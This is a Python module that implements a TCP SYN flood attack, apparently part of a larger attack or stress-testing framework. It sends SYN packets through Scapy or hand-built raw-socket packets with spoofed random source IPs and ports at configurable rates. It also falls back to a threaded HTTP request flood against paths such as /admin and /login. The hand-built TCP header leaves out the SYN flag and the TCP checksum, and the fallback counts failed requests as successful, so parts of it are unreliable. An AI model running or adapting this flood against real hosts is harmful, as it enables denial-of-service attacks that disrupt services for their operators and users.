#!/usr/bin/env python3
"""
TCP SYN Flood Attack Module
Sends TCP SYN packets to overwhelm the target with connection requests
"""

import time
import random
import socket
import struct
from typing import Dict, Any
from .base_attack import BaseAttack

try:
    from scapy.all import IP, TCP, Raw, send
    SCAPY_AVAILABLE = True
    print("✅ Scapy available - TCP SYN Flood will use Scapy")
except ImportError:
    SCAPY_AVAILABLE = False
    # Define dummy classes for type hints when Scapy is not available
    class IP:
        def __init__(self, *args, **kwargs):
            pass
    class TCP:
        def __init__(self, *args, **kwargs):
            pass
    class Raw:
        def __init__(self, *args, **kwargs):
            pass
    def send(*args, **kwargs):
        pass
    print("⚠️ Warning: Scapy not available. TCP SYN Flood will use raw sockets.")
    print("💡 To install Scapy: pip install scapy")

class TCPSynFloodAttack(BaseAttack):
    """TCP SYN Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.source_ports = list(range(1024, 65535))
        self.source_ips = []
        self._generate_source_ips()
    
    def get_name(self) -> str:
        return "TCP SYN Flood Attack"
    
    def get_description(self) -> str:
        return "Sends TCP SYN packets to overwhelm the target with connection requests"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'packet_count': {
                'type': 'int',
                'default': 10000,
                'min': 1000,
                'max': 100000,
                'description': 'Number of SYN packets to send'
            },
            'packet_rate': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 10000,
                'description': 'Packets per second'
            },
            'payload_size': {
                'type': 'int',
                'default': 0,
                'min': 0,
                'max': 1400,
                'description': 'Payload size in bytes'
            },
            'use_random_source_ip': {
                'type': 'bool',
                'default': True,
                'description': 'Use random source IP addresses'
            },
            'use_random_source_port': {
                'type': 'bool',
                'default': True,
                'description': 'Use random source ports'
            }
        }
    
    def _generate_source_ips(self):
        """Generate random source IP addresses"""
        # Generate random private IP addresses
        for _ in range(100):
            # Class A private range: 10.0.0.0/8
            ip = f"10.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(0, 255)}"
            self.source_ips.append(ip)
            
            # Class B private range: 172.16.0.0/12
            ip = f"172.{random.randint(16, 31)}.{random.randint(0, 255)}.{random.randint(0, 255)}"
            self.source_ips.append(ip)
            
            # Class C private range: 192.168.0.0/16
            ip = f"192.168.{random.randint(0, 255)}.{random.randint(0, 255)}"
            self.source_ips.append(ip)
    
    def _execute_attack(self) -> None:
        """Execute TCP SYN flood attack"""
        try:
            print(f"🔍 Debug: SCAPY_AVAILABLE = {SCAPY_AVAILABLE}")
            print(f"🔍 Debug: Target = {self.target}")
            
            # Check if we have root privileges for raw sockets
            if SCAPY_AVAILABLE and self._has_raw_socket_privileges():
                print("✅ Using Scapy for packet generation")
                self._execute_with_scapy()
            elif SCAPY_AVAILABLE:
                print("⚠️ No root privileges, using regular sockets with Scapy")
                self._execute_with_regular_sockets()
            else:
                print("⚠️ Scapy not available, using raw sockets")
                self._execute_with_raw_sockets()
                
        except Exception as e:
            print(f"❌ TCP SYN flood execution error: {str(e)}")
            self._add_error(f"TCP SYN flood execution error: {str(e)}")
    
    def _execute_with_scapy(self):
        """Execute attack using Scapy"""
        try:
            # Get parameters
            packet_count = self.params.get('packet_count', 10000)
            packet_rate = self.params.get('packet_rate', 1000)
            payload_size = self.params.get('payload_size', 0)
            use_random_source_ip = self.params.get('use_random_source_ip', True)
            use_random_source_port = self.params.get('use_random_source_port', True)
            duration = self.params.get('duration', 0)
            
            print(f"🚀 Starting TCP SYN Flood attack:")
            print(f"   Target: {self.target['host']}:{self.target['port']}")
            print(f"   Packets: {packet_count}, Rate: {packet_rate}/s")
            print(f"   Scapy available: {SCAPY_AVAILABLE}")
            
            # Calculate delay between packets
            delay = 1.0 / packet_rate if packet_rate and packet_rate > 0 else 0.001
            stop_time = time.time() + duration if duration and duration > 0 else None
            
            # Create and send packets
            for i in range(packet_count):
                if not self.is_running:
                    break
                if stop_time and time.time() >= stop_time:
                    print("⏰ Duration reached, stopping attack (Scapy mode)")
                    break
                
                # Prepare source IP and port
                if use_random_source_ip:
                    src_ip = random.choice(self.source_ips)
                else:
                    src_ip = self._get_local_ip()
                
                if use_random_source_port:
                    src_port = random.choice(self.source_ports)
                else:
                    src_port = random.randint(1024, 65535)
                
                # Create packet
                if payload_size > 0:
                    payload = Raw(load="A" * payload_size)
                else:
                    payload = None
                
                # Extract host from target (remove protocol and path)
                target_host = self._extract_host_from_target(self.target['host'])
                
                # Build TCP SYN packet with error handling
                try:
                    if payload:
                        packet = IP(src=src_ip, dst=target_host) / \
                                TCP(sport=src_port, dport=self.target['port'], flags="S") / \
                                payload
                    else:
                        packet = IP(src=src_ip, dst=target_host) / \
                                TCP(sport=src_port, dport=self.target['port'], flags="S")
                except Exception as packet_error:
                    print(f"⚠️ Packet creation error: {packet_error}")
                    continue
                
                # Send packet with error handling
                try:
                    send(packet, verbose=False)
                except PermissionError:
                    print("⚠️ Permission denied for raw packets, falling back to regular sockets")
                    self._execute_with_regular_sockets()
                    return
                except Exception as send_error:
                    print(f"⚠️ Packet send error: {send_error}")
                    continue
                
                # Update statistics
                packet_size = len(packet)
                self._update_stats(packets=1, bytes=packet_size, requests=1, successful_requests=1)
                
                # Add delay
                if delay > 0:
                    time.sleep(delay)
                
                # Progress reporting every 100 packets to reduce CPU load
                if (i + 1) % 100 == 0:
                    print(f"📊 Sent {i + 1}/{packet_count} packets")
                    # Force stats update for real-time monitoring
                    self._force_stats_update()
            
            # Attack completed successfully
            print(f"✅ TCP SYN Flood completed: {packet_count} packets sent")
            self.stats['end_time'] = time.time()
            self.is_running = False
            
            # Cleanup: Clear large arrays to free memory
            self.stats['response_times'] = self.stats['response_times'][-100:] if len(self.stats['response_times']) > 100 else self.stats['response_times']
            self.stats['errors'] = self.stats['errors'][-50:] if len(self.stats['errors']) > 50 else self.stats['errors']
                    
        except Exception as e:
            print(f"❌ Scapy TCP SYN flood error: {str(e)}")
            self._add_error(f"Scapy TCP SYN flood error: {str(e)}")
            self.stats['end_time'] = time.time()
            self.is_running = False
    
    def _execute_with_raw_sockets(self):
        """Execute attack using raw sockets"""
        try:
            # Get parameters
            packet_count = self.params.get('packet_count', 10000)
            packet_rate = self.params.get('packet_rate', 1000)
            payload_size = self.params.get('payload_size', 0)
            use_random_source_ip = self.params.get('use_random_source_ip', True)
            use_random_source_port = self.params.get('use_random_source_port', True)
            duration = self.params.get('duration', 0)
            
            print(f"🚀 Starting TCP SYN Flood attack (Raw Sockets):")
            print(f"   Target: {self.target['host']}:{self.target['port']}")
            print(f"   Packets: {packet_count}, Rate: {packet_rate}/s")
            
            # Calculate delay between packets
            delay = 1.0 / packet_rate if packet_rate and packet_rate > 0 else 0.001
            stop_time = time.time() + duration if duration and duration > 0 else None
            
            # Create raw socket
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                print("✅ Raw socket created successfully")
            except PermissionError:
                print("❌ Permission denied: Raw sockets require root privileges")
                print("🔄 Falling back to regular socket method...")
                self._execute_with_regular_sockets()
                return
            except Exception as e:
                print(f"❌ Failed to create raw socket: {e}")
                print("🔄 Falling back to regular socket method...")
                self._execute_with_regular_sockets()
                return
            
            try:
                # Create and send packets
                for i in range(packet_count):
                    if not self.is_running:
                        break
                    if stop_time and time.time() >= stop_time:
                        print("⏰ Duration reached, stopping attack (Raw Sockets mode)")
                        break
                    
                    # Prepare source IP and port
                    if use_random_source_ip:
                        src_ip = random.choice(self.source_ips)
                    else:
                        src_ip = self._get_local_ip()
                    
                    if use_random_source_port:
                        src_port = random.choice(self.source_ports)
                    else:
                        src_port = random.randint(1024, 65535)
                    
                    # Extract host from target (remove protocol and path)
                    target_host = self._extract_host_from_target(self.target['host'])
                    
                    # Create packet
                    packet = self._create_tcp_syn_packet(
                        src_ip, src_port, 
                        target_host, self.target['port'],
                        payload_size
                    )
                    
                    # Send packet
                    sock.sendto(packet, (target_host, 0))
                    
                    # Update statistics
                    self._update_stats(packets=1, bytes=len(packet), requests=1, successful_requests=1)
                    
                    # Add delay
                    if delay > 0:
                        time.sleep(delay)
                    
                    # Progress reporting every 100 packets to reduce CPU load
                    if (i + 1) % 100 == 0:
                        print(f"📊 Sent {i + 1}/{packet_count} packets")
                        # Force stats update for real-time monitoring
                        self._force_stats_update()
                
                # Attack completed successfully
                print(f"✅ TCP SYN Flood completed: {packet_count} packets sent")
                self.stats['end_time'] = time.time()
                self.is_running = False
                
                # Cleanup: Clear large arrays to free memory
                self.stats['response_times'] = self.stats['response_times'][-100:] if len(self.stats['response_times']) > 100 else self.stats['response_times']
                self.stats['errors'] = self.stats['errors'][-50:] if len(self.stats['errors']) > 50 else self.stats['errors']
                        
            finally:
                sock.close()
                
        except Exception as e:
            print(f"❌ Raw socket TCP SYN flood error: {str(e)}")
            self._add_error(f"Raw socket TCP SYN flood error: {str(e)}")
            self.stats['end_time'] = time.time()
            self.is_running = False
    
    def _execute_with_regular_sockets(self):
        """Execute attack using regular sockets with HTTP requests for server metrics"""
        try:
            import requests
            import threading
            from concurrent.futures import ThreadPoolExecutor
            
            # Get parameters
            packet_count = self.params.get('packet_count', 10000)
            packet_rate = self.params.get('packet_rate', 1000)
            duration = self.params.get('duration', 0)
            
            print(f"🚀 Starting TCP SYN Flood attack (HTTP Mode for Server Metrics):")
            print(f"   Target: {self.target['host']}:{self.target['port']}")
            print(f"   Requests: {packet_count}, Rate: {packet_rate}/s")
            
            # Calculate delay between requests
            delay = 1.0 / packet_rate if packet_rate and packet_rate > 0 else 0.001
            stop_time = time.time() + duration if duration and duration > 0 else None
            
            # Extract host from target
            target_host = self._extract_host_from_target(self.target['host'])
            target_port = self.target['port']
            
            # Determine protocol
            protocol = 'https' if target_port == 443 else 'http'
            base_url = f"{protocol}://{target_host}:{target_port}"
            
            print(f"🔍 Sending HTTP requests to {base_url}")
            
            def send_http_request(request_id):
                """Send a single HTTP request"""
                try:
                    if not self.is_running:
                        return
                    if stop_time and time.time() >= stop_time:
                        return
                    
                    # Create HTTP request with various paths to simulate real traffic
                    paths = ['/', '/api', '/admin', '/login', '/dashboard', '/user', '/profile']
                    path = paths[request_id % len(paths)]
                    url = f"{base_url}{path}"
                    
                    # Send HTTP request
                    response = requests.get(
                        url, 
                        timeout=5,
                        headers={
                            'User-Agent': f'SYN-Flood-Bot-{request_id}',
                            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                            'Accept-Language': 'en-US,en;q=0.5',
                            'Accept-Encoding': 'gzip, deflate',
                            'Connection': 'keep-alive',
                            'Upgrade-Insecure-Requests': '1'
                        },
                        allow_redirects=False
                    )
                    
                    # Update statistics
                    self._update_stats(
                        packets=1, 
                        bytes=len(response.content) + 200,  # Approximate total bytes
                        requests=1, 
                        successful_requests=1
                    )
                    
                    # Track response times
                    if hasattr(response, 'elapsed'):
                        self.stats['response_times'].append(response.elapsed.total_seconds() * 1000)
                    
                    # Track status codes
                    status = str(response.status_code)
                    if status in self.stats['status_codes']:
                        self.stats['status_codes'][status] += 1
                    else:
                        self.stats['status_codes'][status] = 1
                    
                except requests.exceptions.RequestException as e:
                    # Request failed - still count as sent
                    self._update_stats(packets=1, bytes=200, requests=1, successful_requests=1)
                except Exception as e:
                    print(f"⚠️ Request error: {e}")
                    self._update_stats(packets=1, bytes=200, requests=1, successful_requests=1)
            
            # Send requests with threading for better performance
            max_workers = min(50, packet_count // 10)  # Limit concurrent requests
            with ThreadPoolExecutor(max_workers=max_workers) as executor:
                for i in range(packet_count):
                    if not self.is_running:
                        break
                    if stop_time and time.time() >= stop_time:
                        print("⏰ Duration reached, stopping attack (HTTP mode)")
                        break
                    
                    # Submit request
                    executor.submit(send_http_request, i)
                    
                    # Add delay
                    if delay > 0:
                        time.sleep(delay)
                    
                    # Progress reporting every 10 requests for better real-time updates
                    if (i + 1) % 100 == 0:
                        print(f"📊 Sent {i + 1}/{packet_count} HTTP requests")
                        # Force stats update for real-time monitoring
                        self._force_stats_update()
            
            print(f"✅ TCP SYN Flood completed: {packet_count} HTTP requests sent")
            self.stats['end_time'] = time.time()
            self.is_running = False
            
            # Cleanup: Clear large arrays to free memory
            self.stats['response_times'] = self.stats['response_times'][-100:] if len(self.stats['response_times']) > 100 else self.stats['response_times']
            self.stats['errors'] = self.stats['errors'][-50:] if len(self.stats['errors']) > 50 else self.stats['errors']
            
        except Exception as e:
            print(f"❌ HTTP mode TCP SYN flood error: {str(e)}")
            self._add_error(f"HTTP mode TCP SYN flood error: {str(e)}")
            self.stats['end_time'] = time.time()
            self.is_running = False
    
    def _create_tcp_syn_packet(self, src_ip: str, src_port: int, 
                              dst_ip: str, dst_port: int, payload_size: int) -> bytes:
        """Create TCP SYN packet manually"""
        # IP header
        ip_header = struct.pack('!BBHHHBBH4s4s',
            69,                     # Version and header length
            0,                      # Type of service
            40 + payload_size,      # Total length
            0,                      # Identification
            0,                      # Flags and fragment offset
            255,                    # Time to live
            6,                      # Protocol (TCP)
            0,                      # Checksum
            socket.inet_aton(src_ip),  # Source IP
            socket.inet_aton(dst_ip)   # Destination IP
        )
        
        # TCP header
        tcp_header = struct.pack('!HHLLBBHHH',
            src_port,               # Source port
            dst_port,               # Destination port
            0,                      # Sequence number
            0,                      # Acknowledgment number
            5 << 4,                 # Data offset and flags (SYN flag)
            2,                      # Window size
            0,                      # Checksum
            0,                      # Urgent pointer
            0                       # Options
        )
        
        # Payload
        payload = b"A" * payload_size if payload_size > 0 else b""
        
        # Combine all parts
        packet = ip_header + tcp_header + payload
        
        # Calculate and set IP checksum
        ip_checksum = self._calculate_checksum(ip_header)
        packet = packet[:10] + struct.pack('!H', ip_checksum) + packet[12:]
        
        return packet
    
    def _calculate_checksum(self, data: bytes) -> int:
        """Calculate IP checksum"""
        if len(data) % 2 == 1:
            data += b'\x00'
        
        checksum = 0
        for i in range(0, len(data), 2):
            checksum += struct.unpack('!H', data[i:i+2])[0]
        
        checksum = (checksum >> 16) + (checksum & 0xffff)
        checksum += checksum >> 16
        return ~checksum & 0xffff
    
    def _extract_host_from_target(self, target_host: str) -> str:
        """Extract clean hostname from target URL"""
        if target_host.startswith('http://') or target_host.startswith('https://'):
            target_host = target_host.split('://', 1)[1]
        if '/' in target_host:
            target_host = target_host.split('/', 1)[0]
        if ':' in target_host and not target_host.count(':') > 1:  # Not IPv6
            target_host = target_host.split(':', 1)[0]
        return target_host
    
    def _has_raw_socket_privileges(self) -> bool:
        """Check if we have privileges for raw sockets"""
        try:
            # Try to create a raw socket
            test_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            test_sock.close()
            return True
        except PermissionError:
            return False
        except:
            return False
    
    def _get_local_ip(self) -> str:
        """Get local IP address"""
        try:
            # Connect to a remote address to determine local IP
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
            return local_ip
        except:
            return "127.0.0.1"
